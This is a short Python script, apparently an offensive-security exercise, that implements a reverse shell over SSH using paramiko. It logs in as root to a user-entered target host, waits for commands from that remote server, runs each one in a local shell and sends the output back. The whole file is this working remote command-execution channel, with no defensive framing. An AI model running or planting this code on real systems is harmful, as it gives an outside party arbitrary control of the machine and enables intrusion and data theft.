import paramiko
import subprocess


def ssh_command(ip, port, user, passwd):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    client.connect(ip, port=port, username=user, password=passwd)

    ssh_session = client.get_transport().open_session()

    if ssh_session.active:
        ssh_session.send(b"Client Connected")

        print("[Server]:", ssh_session.recv(1024).decode())

        try:
            while True:
                command = ssh_session.recv(1024).decode()

                if command == "exit":
                    print("[*] Server requested exit")
                    break

                try:
                    output = subprocess.check_output(
                        command, shell=True, stderr=subprocess.STDOUT
                    )
                except Exception as e:
                    output = str(e).encode()

                ssh_session.send(output)

        except Exception as e:
            print(f"[!] Error: {e}")

    client.close()


if __name__ == "__main__":
    import getpass

    user = "root"
    passwd = getpass.getpass("Enter SSH password: ")

    ip = input("Enter target IP: ")
    port = int(input("Enter SSH port (default 2222): ") or 2222)

    ssh_command(ip, port, user, passwd)